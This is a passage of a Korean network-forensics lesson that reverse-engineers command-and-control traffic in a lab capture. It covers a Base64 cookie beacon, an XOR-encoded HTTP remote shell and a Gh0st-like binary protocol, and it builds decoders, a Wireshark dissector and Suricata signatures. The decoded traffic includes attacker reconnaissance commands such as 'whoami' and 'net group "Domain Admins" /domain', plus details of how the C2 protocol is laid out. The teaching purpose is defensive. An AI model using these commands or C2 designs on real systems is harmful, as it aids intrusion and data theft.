      1 YWN0PWhlbGxvO2NpZD00ODE3O2hvc3Q9V1MtMDY0NDt1c2VyPWpraW07dmVyPTIuMzs=
     16 YWN0PXBvbGw7Y2lkPTQ4MTc7
$ for c in YWN0PWhlbGxvO2NpZD00ODE3O2hvc3Q9V1MtMDY0NDt1c2VyPWpraW07dmVyPTIuMzs= YWN0PXBvbGw7Y2lkPTQ4MTc7; do echo $c | base64 -d; echo; done
act=hello;cid=4817;host=WS-0644;user=jkim;ver=2.3;
act=poll;cid=4817;
$ tshark -r case58.pcap -t ad -Y http.set_cookie -T fields -e _ws.col.Time -e http.set_cookie | cut -c12-
10:30:07.291097	t=ZG89c2hlbGw7dG89L3NlYXJjaDQ4MjEzO2tleT1hNzs=
$ echo ZG89c2hlbGw7dG89L3NlYXJjaDQ4MjEzO2tleT1hNzs= | base64 -d; echo
do=shell;to=/search48213;key=a7;
```

- `Cookie`가 **첫 번째 헤더**&#8203;이고 `Host`보다 앞이에요. User-Agent는 Chrome인데 Chrome의 순서가 아니에요. **User-Agent는 거짓말할 수 있지만 헤더 순서는 잘 안 고쳐요.**
- 쿠키 값은 `이름=값` 꼴이 아니라 Base64 덩어리예요. 풀면 `act=hello;cid=4817;host=WS-0644;user=jkim;ver=2.3;`, 그 뒤로는 `act=poll;cid=4817;`이에요. 첫 접속에서 PC 정보를 등록하고, 이후 명령을 묻는 구조예요.
- 서버 응답은 내내 빈 본문이다가 10:30:07에 `Set-Cookie`로 `do=shell;to=/search48213;key=a7;`을 보냈어요. **다음 단계(8절)의 주소와 키를 미리 알려 준 셈**&#8203;이에요.

같은 내용을 CyberChef로 푼다면 이런 레시피예요(요청 원문을 붙여 넣는 경우).

```json
[
  { "op": "Regular expression", "args": ["User defined", "^Cookie: (.*)$", true, true, false, false, false, false, "List capture groups"] },
  { "op": "From Base64", "args": ["A-Za-z0-9+/=", true, false] },
  { "op": "Split", "args": [";", "\\n"] }
]
```

### 7.2 흐름: 비컨 간격 { #beacon-interval }

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -Y 'ip.dst==198.51.100.77 && http.request.method==GET' -T fields -e frame.time_delta_displayed | tail -n +2 | sort -n | sed -n '1p;$p'
57.603370000
62.047434000
```

GET 사이 간격이 57.6~62.0초예요. "60초 ± 몇 초"의 **지터(흔들림)**&#8203;를 넣은 비컨이에요(5.3강, 5.5강). 간격 자체도 흐름 지표가 돼요.

## 8. 프로토콜 C: HTTP 위의 XOR 바이너리 { #protocol-c }

10:31에 같은 서버로 POST가 세 번 나갔어요.

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -t ad -Y 'http.request.method==POST' -T fields -e _ws.col.Time -e http.request.uri -e http.user_agent -e http.content_length | cut -c12-
10:31:02.031000	/search48213?h1=DEDIDBDH	Mozilla/5.0 (compatible;Windows NT 10.0)	144
10:31:08.031000	/search48213?h1=DEDIDBDH	Mozilla/5.0 (compatible;Windows NT 10.0)	64
10:31:17.131000	/search48213?h1=DEDIDBDH	Mozilla/5.0 (compatible;Windows NT 10.0)	432
$ python3 -c "s='DEDIDBDH'; print(bytes((ord(s[i])-65)*16+ord(s[i+1])-65 for i in range(0,len(s),2)))"
b'4817'
```

- URI `/search48213`은 7절의 `Set-Cookie`가 알려 준 경로 그대로예요.
- `h1=DEDIDBDH`는 **A~P 16글자만** 써요. 16 = 4비트(니블)라서, 글자 둘을 한 바이트로 보면(A=0 … P=15) `4817`이 돼요. 7절 쿠키의 `cid=4817`과 같으니 **두 통신이 같은 감염 PC의 것**&#8203;임을 이어 줘요.

이렇게 **흔한 프로토콜에 직접 만든 바이너리 데이터를 섞으면** 헤더는 정상처럼 보여 웹 프록시 같은 전통적인 탐지를 피하기 쉬워요. 분석하려면 HTTP와 **바이너리에서 패턴 찾기**&#8203;를 함께 알아야 해요. 본문을 봐요.

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -Y 'http.request.method==POST' -T fields -e http.file_data | head -1 | xxd -r -p | xxd | head -9
00000000: eace c4d5 c8d4 c8c1 d387 f0ce c9c3 c8d0  ................
00000010: d487 fcf1 c2d5 d4ce c8c9 8796 9789 9789  ................
00000020: 969e 9793 9289 9295 9390 faaa ad8f c48e  ................
00000030: 87ea cec4 d5c8 d4c8 c1d3 87e4 c8d5 d7c8  ................
00000040: d5c6 d3ce c8c9 8987 e6cb cb87 d5ce c0cf  ................
00000050: d3d4 87d5 c2d4 c2d5 d1c2 c389 aaad aaad  ................
00000060: e49d fbf2 d4c2 d5d4 fbcd ccce cafb e6d7  ................
00000070: d7e3 c6d3 c6fb ebc8 c4c6 cbfb f3c2 cad7  ................
00000080: 99a7 a7a7 a7a7 a7a7 a7a7 a7a7 a7a7 a7a7  ................
$ tshark -r case58.pcap -Y 'http.request.method==POST' -T fields -e http.file_data | python3 scripts/xor58.py
#1 len=144 (len%16=0) printable=0 top=[('0xa7', 15), ('0xc8', 10), ('0xd5', 9)] tail=a7 a7 a7 a7 a7 a7 a7 a7
#2 len=64 (len%16=0) printable=0 top=[('0xa7', 10), ('0xfb', 6), ('0xc6', 4)] tail=a7 a7 a7 a7 a7 a7 a7 a7
#3 len=432 (len%16=0) printable=0 top=[('0x8a', 81), ('0x87', 66), ('0xc2', 23)] tail=fb f3 c2 ca d7 99 a7 a7
```

- 본문에 **출력 가능한 바이트가 하나도 없어요**(`printable=0`). 평문 텍스트가 아니라는 뜻이에요.
- 길이가 모두 **16의 배수**&#8203;이고, 끝이 `a7`의 반복이에요. 블록 경계(보통 64비트나 128비트)에 맞추려고 `0x00`으로 채운 뒤 XOR하면, 0 XOR 키 = 키라서 **채운 자리에 키가 그대로 드러나요.** 7절의 `key=a7`과도 맞아요.

??? example "xor58.py — 바이트 통계와 한 바이트 XOR 해독"
    ```python
    """Hex HTTP bodies on stdin: show length, top byte values, then XOR-decode with --key."""
    import sys, collections
    key = int(sys.argv[2], 16) if len(sys.argv) > 2 and sys.argv[1] == '--key' else None
    for i, line in enumerate(sys.stdin, 1):
        if not line.strip(): continue
        b = bytes.fromhex(line.split()[-1])
        if key is None:
            top = collections.Counter(b).most_common(3)
            tail = b[-8:].hex(' ')
            print(f'#{i} len={len(b)} (len%16={len(b) % 16}) printable={sum(32 <= x < 127 for x in b)} '
                  f'top={[(f"0x{v:02x}", c) for v, c in top]} tail={tail}')
        else:
            print(f'--- #{i}'); print(bytes(x ^ key for x in b).rstrip(b'\x00').decode('latin-1').replace('\r', ''))
    ```

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -Y 'http.request.method==POST' -T fields -e http.file_data | python3 scripts/xor58.py --key a7
--- #1
Microsoft Windows [Version 10.0.19045.5247]
(c) Microsoft Corporation. All rights reserved.

C:\Users\jkim\AppData\Local\Temp>
--- #2
whoami
corp\jkim

C:\Users\jkim\AppData\Local\Temp>
--- #3
net group "Domain Admins" /domain
The request will be processed at a domain controller for domain corp.example.

Group name     Domain Admins
Comment        Designated administrators of the domain

Members

-------------------------------------------------------------------------------
Administrator            adm-yhan                 svc-backup
The command completed successfully.

C:\Users\jkim\AppData\Local\Temp>
$ tshark -r case58.pcap -Y 'http.response && ip.src==198.51.100.77 && http.content_length>0' -T fields -e http.file_data | python3 scripts/xor58.py --key a7
--- #1
whoami

--- #2
net group "Domain Admins" /domain

--- #3
exit
```

PC가 보낸 것은 **Windows 명령 프롬프트 화면**&#8203;이고, 서버 응답은 **다음에 실행할 명령**&#8203;이에요. 요청에 프롬프트가 실리고 응답에 명령이 오는, 단순하지만 효과적인 원격 셸이에요. 공격자는 `whoami`로 계정을 보고, `net group "Domain Admins" /domain`으로 **도메인 관리자 계정**(Administrator, adm-yhan, svc-backup)을 확인한 뒤 `exit`했어요. 이 계정들은 즉시 확인 대상이에요.

CyberChef 레시피로는 이렇게 돼요(본문 16진 문자열을 붙여 넣는 경우).

```json
[
  { "op": "From Hex", "args": ["Auto"] },
  { "op": "XOR", "args": [{ "option": "Hex", "string": "a7" }, "Standard", false] }
]
```

## 9. 프로토콜 D: 순수 바이너리 프로토콜 { #protocol-d }

**바이너리 프로토콜**&#8203;은 사람이 읽으라고 만든 게 아니에요. 프로그램이 해석하니 메시지가 촘촘하고 인코딩이 다양해서 빠르게 주고받을 수 있어요. 대신 보통 **메타데이터**, 특히 **뒤따르는 데이터의 길이**&#8203;를 함께 보내야 해요. 받는 쪽이 얼마만큼 읽을지 알아야 하니까요.

### 9.1 443번 포트인데 TLS가 아니다 { #not-tls }

**(직접 실행 결과)**

```text
$ tshark -r case58.pcap -q -z conv,tcp | sed -n '1,7p'
================================================================================
TCP Conversations
Filter:<No Filter>
                                                           |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                                           | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
10.10.6.44:51316           <-> 192.0.2.150:443                 11 718 bytes      16 5392 bytes      27 6110 bytes  2101.000000000       105.0780
10.10.6.44:51155           <-> 203.0.113.45:80                 17 19 kB           6 482 bytes      23 19 kB       441.200000000         0.1080
$ tshark -r case58.pcap -Y 'tcp.port==443 && tcp.len>0' -T fields -e frame.number -e ip.src -e tcp.len -e _ws.col.Protocol -e _ws.col.Info
290	10.10.6.44	107	TCP	51316 → 443 [PSH, ACK] Seq=1 Ack=1 Win=64240 Len=107
292	192.0.2.150	26	TCP	443 → 51316 [PSH, ACK] Seq=1 Ack=108 Win=64240 Len=26
294	10.10.6.44	22	TCP	51316 → 443 [PSH, ACK] Seq=108 Ack=27 Win=64240 Len=22
296	192.0.2.150	22	TCP	443 → 51316 [PSH, ACK] Seq=27 Ack=130 Win=64240 Len=22
298	10.10.6.44	58	TCP	51316 → 443 [PSH, ACK] Seq=130 Ack=49 Win=64240 Len=58
300	192.0.2.150	76	TCP	443 → 51316 [PSH, ACK] Seq=49 Ack=188 Win=64240 Len=76
302	10.10.6.44	1400	TCP	51316 → 443 [PSH, ACK] Seq=188 Ack=125 Win=64240 Len=1400
303	10.10.6.44	1400	SSL	Continuation Data
304	10.10.6.44	1400	SSL	Continuation Data
305	10.10.6.44	97	SSL	Continuation Data
307	10.10.6.44	22	TCP	51316 → 443 [PSH, ACK] Seq=4485 Ack=125 Win=64240 Len=22
309	10.10.6.44	22	TCP	51316 → 443 [PSH, ACK] Seq=4507 Ack=125 Win=64240 Len=22
```

10:40부터 `192.0.2.150:443`과 약 105초짜리 연결이 있어요. 포트는 HTTPS인데 **Client Hello가 없어요.** Wireshark는 첫 데이터를 TLS로 해석하지 못해 `TCP`로 두고, 중간의 큰 세그먼트들은 포트만 보고 `SSL Continuation Data`라고 붙였어요. **포트 번호로 붙인 프로토콜 이름을 믿으면 안 돼요.** 이런 연결을 막는 가장 쉬운 방법은 443번으로 나가는 **TLS가 아닌 통신을 프록시·방화벽에서 차단**&#8203;하는 거예요.

### 9.2 구조 읽기 { #binary-structure }

tcpflow로 방향별 바이트 흐름을 뽑아 앞부분을 봐요.

**(직접 실행 결과)**

```text
$ rm -rf flows; tcpflow -r case58.pcap -o flows 'tcp port 443' >/dev/null 2>&1; ls flows | grep -v xml
010.010.006.044.51316-192.000.002.150.00443
192.000.002.150.00443-010.010.006.044.51316
$ xxd -l 112 flows/010.010.006.044.51316-192.000.002.150.00443
00000000: 4c75 6d65 6e6b 0000 00ba 0000 0078 da4b  Lumenk.......x.K
00000010: 3bc0 c9c0 c098 eac5 c010 1eac 6b60 6662  ;...........k`fb
00000020: c280 0b84 67e6 a5e4 9717 2b18 1a28 b8e6  ....g.....+..(..
00000030: 95a4 1615 1465 16a7 2a18 1979 1831 1005  .....e..*..y.1..
00000040: b2b2 3373 f1c9 7b02 0dcd d108 d254 70ce  ..3s..{......Tp.
00000050: 2f4a d508 f1d5 54c8 34d5 3534 3035 3050  /J....T.4.54050P
00000060: 700e 08c5 540f 008d cd15 fe4c 756d 656e  p...T......Lumen
$ python3 scripts/lumen58.py flows/010.010.006.044.51316-192.000.002.150.00443
off=0     magic=Lumen total=107   raw_len=186   decompressed=186   opcode=0x66 first=b'\xc0\t\x00\x00\x01eJ\x00\x00WS-0644\x00\x00\x00\x00\x00\x00\x00\x00'
off=107   magic=Lumen total=22    raw_len=1     decompressed=1     opcode=0x0f first=b''
off=129   magic=Lumen total=58    raw_len=47    decompressed=47    opcode=0x21 first=b'C\x00:\x00\\\x00|\x00D\x00:\x00\\\x00|\x00\\\x00\\\x00f\x00s\x00'
off=187   magic=Lumen total=4297  raw_len=10952 decompressed=10952 opcode=0x31 first=b'\xc3*\x00\x00Quarterly budget rev'
off=4484  magic=Lumen total=22    raw_len=1     decompressed=1     opcode=0x0f first=b''
off=4506  magic=Lumen total=22    raw_len=1     decompressed=1     opcode=0x0f first=b''
$ python3 scripts/lumen58.py flows/192.000.002.150.00443-010.010.006.044.51316
off=0     magic=Lumen total=26    raw_len=5     decompressed=5     opcode=0x01 first=b'\x1e\x00\x00\x00'
off=26    magic=Lumen total=22    raw_len=1     decompressed=1     opcode=0x20 first=b''
off=48    magic=Lumen total=76    raw_len=65    decompressed=65    opcode=0x30 first=b'D\x00:\x00\\\x00F\x00i\x00n\x00a\x00n\x00c\x00e\x00\\\x00b\x00'
```

- 처음 5바이트 `Lumen`은 **고정 문자열(매직)**&#8203;이에요. 107번째 바이트에서 다시 `Lumen`이 시작돼요.
- 다음 4바이트 `6b 00 00 00` = 리틀 엔디언 107. 첫 메시지 **전체 길이**&#8203;와 같아요.
- 다음 4바이트 `ba 00 00 00` = 186. 무엇의 길이일까요?
- 그다음 `78 da`는 **zlib 압축 데이터의 시작**&#8203;으로 자주 보이는 값이에요(`78 01`, `78 9c`, `78 da`). 압축을 풀어 보면 정확히 186바이트가 나와요. 즉 **압축 전 길이**&#8203;예요.

??? example "lumen58.py — 매직, 길이 필드, zlib 해제"
    ```python
    """Parse a tcpflow file of the Lumen protocol: magic, lengths, zlib payload."""
    import struct, sys, zlib
    data = open(sys.argv[1], 'rb').read(); off = 0
    while off + 13 <= len(data):
        magic, total, raw_len = data[off:off+5], *struct.unpack('<II', data[off+5:off+13])
        raw = zlib.decompress(data[off+13:off+total])
        print(f'off={off:<5} magic={magic.decode()} total={total:<5} raw_len={raw_len:<5} '
              f'decompressed={len(raw):<5} opcode=0x{raw[0]:02x} first={raw[1:25]!r}')
        off += total
    ```

구조는 `매직 5바이트 + 전체 길이 4바이트 + 압축 전 길이 4바이트 + zlib 데이터`로 정리돼요. 첫 메시지를 풀어 봐요.

**(직접 실행 결과)**

```text
$ dd if=flows/010.010.006.044.51316-192.000.002.150.00443 bs=1 skip=13 count=94 status=none | python3 -c 'import sys,zlib; sys.stdout.buffer.write(zlib.decompress(sys.stdin.buffer.read()))' | xxd
00000000: 66c0 0900 0001 654a 0000 5753 2d30 3634  f.....eJ..WS-064
00000010: 3400 0000 0000 0000 0000 0000 0000 0000  4...............
00000020: 0000 0000 0000 0000 0000 5769 6e64 6f77  ..........Window
00000030: 7320 3130 2045 6e74 6572 7072 6973 6520  s 10 Enterprise 
00000040: 3232 4832 0000 0000 0000 0000 0000 0000  22H2............
00000050: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000060: 0000 0000 0000 0000 0000 6a6b 696d 0000  ..........jkim..
00000070: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000080: 0000 0000 0000 0000 0000 496e 7465 6c28  ..........Intel(
00000090: 5229 2043 6f72 6528 544d 2920 6935 2d31  R) Core(TM) i5-1
000000a0: 3035 3030 2043 5055 0000 0000 0000 0000  0500 CPU........
000000b0: 0000 0000 0000 0000 0000                 ..........
```

CyberChef로는 메시지 하나의 16진 문자열을 넣고 헤더 13바이트를 버린 뒤 zlib을 풀면 돼요.

```json
[
  { "op": "From Hex", "args": ["Auto"] },
  { "op": "Drop bytes", "args": [0, 13, false] },
  { "op": "Zlib Inflate", "args": [0, 0, "Adaptive", false, false] },
  { "op": "To Hexdump", "args": [16, false, false, false] }
]
```

첫 바이트 `0x66` 다음에 `c0 09 00 00`(2496, CPU MHz로 보임), `01`(있음/없음 플래그), `65 4a 00 00`(19045, Windows 10 22H2의 빌드 번호), 그리고 0으로 채운 고정 길이 문자열(호스트 이름 32, OS 64, 사용자 32, CPU 48바이트)이에요. **감염 직후 보내는 시스템 정보(로그인) 메시지**&#8203;라고 봐요. 다른 메시지의 첫 바이트는 `0x0f`(1바이트뿐, 30초마다 → 하트비트), `0x20`→`0x21`(서버가 묻고 PC가 드라이브 목록을 UTF-16으로 답함), `0x30`→`0x31`(서버가 파일 경로를 주고 PC가 10 KB 넘는 데이터를 보냄)이에요. **첫 바이트가 명령 코드(opcode)**&#8203;라는 가설이 서요.

!!! info "실제 사례와 비교"
    이 구조는 소스 코드가 널리 퍼진 원격 관리 도구 **Gh0st RAT**&#8203;의 헤더와 같은 꼴이에요. Gh0st RAT은 `Gh0st` 같은 5바이트 표시, 전체 길이 4바이트, 압축 전 길이 4바이트, zlib 압축 데이터로 메시지를 보내고, 변종들은 5바이트 표시를 다른 문자열로 바꿔 써요. 2009년 여러 나라 대사관 등을 겨냥한 GhostNet 조사로 유명해졌고, 지금도 변종이 보고돼요. **표시 문자열은 쉽게 바뀌지만 "길이 두 개 + zlib" 구조는 남는다**&#8203;는 점이 지표를 만들 때 중요해요.

## 10. 디코더 만들기: Wireshark Lua 디섹터 { #decoder }

구조를 알았으니 **매번 손으로 풀지 않도록** 디섹터를 만들어요. 아래 Lua 스크립트는 `Lumen`으로 시작하는 TCP 데이터를 찾아(휴리스틱), 길이 필드로 메시지를 나누고(여러 세그먼트에 걸치면 재조립 요청), zlib을 풀어 명령 코드별로 필드를 보여 줘요. **명령 이름은 우리 가설**&#8203;이라 프로토콜 이름에 "(hypothesised)"를 붙였어요.

??? example "lumen58.lua — Lumen 프로토콜 디섹터"
    ```lua
    -- lumen58.lua: Wireshark/tshark dissector for the "Lumen" protocol seen in case58.pcap.
    -- Field names and opcode meanings are the analyst's working hypotheses, not a vendor spec.
    local p = Proto("lumen", "Lumen C2 (hypothesised)")
    local f = p.fields
    f.magic   = ProtoField.string("lumen.magic", "Magic")
    f.total   = ProtoField.uint32("lumen.total_len", "Total length (header + zlib)")
    f.rawlen  = ProtoField.uint32("lumen.raw_len", "Uncompressed length")
    f.opcode  = ProtoField.uint8("lumen.opcode", "Opcode", base.HEX, {
      [0x01]="ACK (server)", [0x0f]="HEARTBEAT", [0x20]="LIST_DRIVES (server)",
      [0x21]="DRIVE_LIST", [0x30]="GET_FILE (server)", [0x31]="FILE_DATA", [0x66]="LOGIN" })
    f.cpu     = ProtoField.uint32("lumen.cpu_mhz", "CPU MHz")
    f.webcam  = ProtoField.bool("lumen.webcam", "Webcam present")
    f.build   = ProtoField.uint32("lumen.os_build", "OS build")
    f.host    = ProtoField.stringz("lumen.hostname", "Hostname")
    f.os      = ProtoField.stringz("lumen.os", "OS name")
    f.user    = ProtoField.stringz("lumen.user", "User")
    f.cpuname = ProtoField.stringz("lumen.cpu", "CPU")
    f.interval= ProtoField.uint32("lumen.interval", "Heartbeat interval (s)")
    f.text    = ProtoField.string("lumen.text", "Text (UTF-16LE)")
    f.flen    = ProtoField.uint32("lumen.file_len", "File length")
    f.fhead   = ProtoField.string("lumen.file_head", "File first line")

    local HDR = 13
    local function body(raw, tree, pinfo)
      local op = raw(0,1):uint()
      tree:add(f.opcode, raw(0,1))
      local name = ({[0x01]="ACK",[0x0f]="HEARTBEAT",[0x20]="LIST_DRIVES",[0x21]="DRIVE_LIST",
                     [0x30]="GET_FILE",[0x31]="FILE_DATA",[0x66]="LOGIN"})[op] or string.format("0x%02x", op)
      if op == 0x66 then
        tree:add_le(f.cpu, raw(1,4)); tree:add(f.webcam, raw(5,1)); tree:add_le(f.build, raw(6,4))
        tree:add(f.host, raw(10,32)); tree:add(f.os, raw(42,64)); tree:add(f.user, raw(106,32)); tree:add(f.cpuname, raw(138,48))
        name = name .. " host=" .. raw(10,32):stringz() .. " user=" .. raw(106,32):stringz()
      elseif op == 0x01 then tree:add_le(f.interval, raw(1,4))
      elseif op == 0x21 or op == 0x30 then
        local s = raw(1):le_ustring()  -- UTF-16LE
        tree:add(f.text, raw(1), s); name = name .. " " .. s
      elseif op == 0x31 then
        tree:add_le(f.flen, raw(1,4))
        local line = raw(5):string():match("^[^\n]*")
        tree:add(f.fhead, raw(5, #line), line); name = name .. " len=" .. raw(1,4):le_uint()
      end
      return name
    end

    local function dissect(tvb, pinfo, tree)
      local off, names = 0, {}
      while off < tvb:len() do
        if tvb:len() - off < HDR then pinfo.desegment_offset = off; pinfo.desegment_len = DESEGMENT_ONE_MORE_SEGMENT; return end
        local total = tvb(off+5,4):le_uint()
        if tvb:len() - off < total then pinfo.desegment_offset = off; pinfo.desegment_len = total - (tvb:len() - off); return end
        local t = tree:add(p, tvb(off, total))
        t:add(f.magic, tvb(off,5)); t:add_le(f.total, tvb(off+5,4)); t:add_le(f.rawlen, tvb(off+9,4))
        local raw = tvb(off+HDR, total-HDR):uncompress("zlib payload")
        if raw then table.insert(names, body(raw, t, pinfo)) end
        off = off + total
      end
      pinfo.cols.protocol = "LUMEN"
      pinfo.cols.info = table.concat(names, "; ")
    end
    p.dissector = dissect

    local function heur(tvb, pinfo, tree)
      if tvb:len() < HDR or tvb(0,5):string() ~= "Lumen" then return false end
      pinfo.conversation = p
      dissect(tvb, pinfo, tree)
      return true
    end
    p:register_heuristic("tcp", heur)
    ```

!!! tip "root로는 Lua가 안 돌아요"
    실습 환경의 tshark 4.2.2는 root로 실행하면 Lua 스크립트를 실행하지 않았어요(오류 없이 무시). 원래 패킷 분석 도구는 일반 사용자로 실행하는 게 맞으니(1.10강), 일반 계정 `analyst`로 실행했어요. 휴리스틱이 443번의 TLS 해석보다 먼저 시도되도록 `tcp.try_heuristic_first`를 켰어요.

**(직접 실행 결과)**

```text
$ su analyst -c "cd /tmp && tshark -r case58.pcap -X lua_script:lumen58.lua -o tcp.try_heuristic_first:TRUE -Y lumen -T fields -e frame.number -e ip.src -e _ws.col.Info"
290	10.10.6.44	LOGIN host=WS-0644 user=jkim
292	192.0.2.150	ACK
294	10.10.6.44	HEARTBEAT
296	192.0.2.150	LIST_DRIVES
298	10.10.6.44	DRIVE_LIST C:\|D:\|\\fs01\projects
300	192.0.2.150	GET_FILE D:\Finance\budget-2027-draft.csv
305	10.10.6.44	FILE_DATA len=10947
307	10.10.6.44	HEARTBEAT
309	10.10.6.44	HEARTBEAT
$ su analyst -c "cd /tmp && tshark -r case58.pcap -X lua_script:lumen58.lua -o tcp.try_heuristic_first:TRUE -Y 'lumen.opcode==0x66' -O lumen" | sed -n '5,$p'
Lumen C2 (hypothesised)
    Magic: Lumen
    Total length (header + zlib): 107
    Uncompressed length: 186
    Opcode: LOGIN (0x66)
    CPU MHz: 2496
    Webcam present: True
    OS build: 19045
    Hostname: WS-0644
    OS name: Windows 10 Enterprise 22H2
    User: jkim
    CPU: Intel(R) Core(TM) i5-10500 CPU

$ su analyst -c "cd /tmp && tshark -r case58.pcap -X lua_script:lumen58.lua -o tcp.try_heuristic_first:TRUE -Y 'lumen.opcode==0x31' -T fields -e lumen.file_len -e lumen.file_head"
10947	Quarterly budget review 2027 (draft)
```

이제 이 pcap(그리고 같은 프로토콜의 다른 pcap)에서 **공격자가 한 일**&#8203;이 바로 보여요. 10:40에 로그인, 드라이브 목록 요청(C:, D:, 그리고 공유 폴더 `\\fs01\projects`까지), `D:\Finance\budget-2027-draft.csv` 요청, 그리고 약 11 KB의 파일 전송이에요. 첫 줄 `Quarterly budget review 2027 (draft)`로 **어떤 문서가 나갔는지**&#8203;도 확인돼요.

디코더는 처음부터 완벽할 필요가 없어요. 실제 RAT 프로토콜은 명령 코드가 수십 개이고 저마다 구조가 달라서 전부 풀려면 큰 작업이에요. 지금 본 명령만 먼저 풀고, 새 코드가 보이면 그때 추가해요. MITRE의 ChopShop, 미 육군 연구소(ARL)의 Dshell 같은 프레임워크가 이런 디코더를 모듈로 만들어 붙이는 구조이고, Gh0st RAT 디코더 같은 공개 예도 있어요.

## 11. 지표와 서명 { #signatures }

분석에서 얻은 지표를 Suricata 서명으로 바꿔요. 각 서명은 **이 사례의 가설**&#8203;이니, 운영에 넣기 전에 정상 트래픽에서 오탐을 시험해요.

??? example "local58.rules — 분석에서 나온 Suricata 서명 5개"
    ```text
    # Lesson 5.8: signatures written from network analysis only (hypotheses; tune before production)
    alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB58 A: hostname and IP embedded in User-Agent"; flow:established,to_server; http.user_agent; pcre:"/\x3b [A-Za-z0-9-]+\x3b \d{1,3}(\.\d{1,3}){3}\)$/"; classtype:trojan-activity; sid:5800001; rev:1;)
    alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"LAB58 A: encoded command comment before HTML document"; flow:established,to_client; file.data; content:"<!--rv:"; startswith; pcre:"/^<!--rv:[A-Za-z0-9+\/=]+\(\d{1,3}\)-->/"; classtype:trojan-activity; sid:5800002; rev:1;)
    alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB58 B: Cookie sent before Host header"; flow:established,to_server; http.header_names; content:"|0d 0a|Cookie|0d 0a|Host|0d 0a|"; startswith; classtype:trojan-activity; sid:5800003; rev:1;)
    alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB58 C: POST /search<digits>?h1=<A-P letters>"; flow:established,to_server; http.method; content:"POST"; http.uri; content:"/search"; startswith; pcre:"/^\/search\d+\?h1=[A-P]+$/"; classtype:trojan-activity; sid:5800004; rev:1;)
    alert tcp $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB58 D: Lumen binary header (magic + plausible lengths)"; flow:established,to_server; content:"Lumen"; offset:0; depth:5; byte_test:4,>,13,5,little; byte_test:4,<,10000000,9,little; classtype:trojan-activity; sid:5800005; rev:1;)
    ```

**(직접 실행 결과)**

```text
$ rm -rf sur; mkdir sur; suricata -r case58.pcap -S scripts/local58.rules -l sur -k none --runmode single >/dev/null 2>&1; cut -d']' -f3- sur/fast.log | cut -d'[' -f1 | sort | uniq -c
      3  LAB58 A: encoded command comment before HTML document 
      4  LAB58 A: hostname and IP embedded in User-Agent 
     17  LAB58 B: Cookie sent before Host header 
      3  LAB58 C: POST /search<digits>?h1=<A-P letters> 
      7  LAB58 D: Lumen binary header (magic + plausible lengths) 
$ grep -c . sur/fast.log
34
```

- A: User-Agent의 호스트 이름·IP(요청 4건: 페이지 3 + 실행 파일 1), 문서 앞 주석(응답 3건)
- B: `Cookie`가 `Host`보다 앞(17건 = 비컨 전부). 헤더 이름 순서를 보는 `http.header_names` 버퍼를 썼어요. 인트라넷의 정상 브라우저 요청 4건은 걸리지 않았어요.
- C: `/search<숫자>?h1=<A~P 글자>`(3건)
- D: `Lumen` + 그럴듯한 길이 값(7건). PC가 보낸 메시지는 6개인데 7건이에요. 같은 시각(10:41:57)에 2건이 있어, 마지막 하트비트가 연결을 닫을 때 한 번 더 검사된 것으로 보여요. **경보 건수를 메시지 수로 바로 읽지 말아요.**

서명별로 버티는 힘이 달라요. 매직 문자열이나 User-Agent는 공격자가 쉽게 바꾸지만, **헤더 순서, 길이 필드 두 개 + zlib 구조, 16바이트 채움 + XOR 같은 구현 습관**&#8203;은 코드를 고쳐야 바뀌어서 더 오래가요. 가능하면 이런 구조적 특징을 서명에 넣어요(예: D에서 매직 대신 "오프셋 5~8의 값 = 메시지 길이"를 검사).

## 12. 분석 결과 정리 { #findings }

| | A: 웹 페이지 명령 | B: 쿠키 비컨 | C: XOR 셸 | D: Lumen |
| --- | --- | --- | --- | --- |
| 캡슐화 | HTTP(정상 사이트 80) | HTTP(8080) | HTTP POST(8080) | TCP 443(TLS 아님) |
| 구조 | 문서 앞 주석 `rv:<Base64>(N)` | 첫 헤더 Cookie에 Base64 `키=값;` | 16바이트 채움 본문 | 매직 + 길이 2개 + zlib, 첫 바이트 명령 코드 |
| 흐름 | 약 10분 간격 | 약 60초(57.6~62.0초) | 요청 = 화면, 응답 = 명령 | 30초 하트비트, 명령 → 응답 |
| 기능 | 내려받기, 대기 | 등록, 명령 확인, 다음 단계 지시 | 명령 실행 | 시스템 정보, 드라이브 목록, 파일 가져가기 |
| 인코딩 | Base64 + XOR(키 = N) | Base64 | XOR `0xa7` | zlib(압축, 암호 아님) |
| 핵심 결과 | `svcupd.exe` 내려받음 | cid 4817, jkim | 도메인 관리자 계정 조회 | `budget-2027-draft.csv` 유출 |

통신만으로 **악성코드 없이** 감염 경로, 공격자의 정찰, 유출된 문서까지 꽤 정확하게 그렸어요. 악성코드 분석 결과가 나오면 이 표의 가설(명령 이름, 플래그 의미)을 확인하거나 고쳐요.

## 13. 2026년 기준 보충 { #updates-2026 }

- **[보충] Wireshark Lua API**: Wireshark 4.6은 Lua에 `Conversation` 객체와 Libgcrypt 대칭 암호 함수를 추가했어요. 키를 알아낸 AES 같은 사용자 정의 암호도 디섹터 안에서 바로 풀 수 있어요. 이번 실습은 4.2.2라서 쓰지 않았어요.
- **[보충] Zeek Spicy**: Zeek은 5.0부터 Spicy를 기본으로 포함해, 파서를 선언형 문법으로 써서 로그로 남길 수 있어요. 디섹터가 사람이 pcap을 볼 때 쓰는 도구라면, Spicy 파서는 **센서에서 계속 돌리는** 디코더예요.
- **[보충] CyberChef**: 이 회차의 Base64, XOR, zlib(`Zlib Inflate`), 16진 변환은 모두 CyberChef 레시피로도 할 수 있어요. 레시피를 사건 기록에 남기면 다른 사람이 같은 해독을 재현하기 쉬워요.

## 14. 정리 { #summary }

- 프로토콜 리버싱의 목표는 **추가 탐지 지표**&#8203;와 **디코더**&#8203;예요. 전부 이해할 필요는 없고, 쓸 만큼 알면 돼요.
- **구조, 흐름, 캡슐화, 기능, 인코딩**&#8203;을 빈칸 채우듯 채워요. 관찰과 가설은 구분해 적어요.
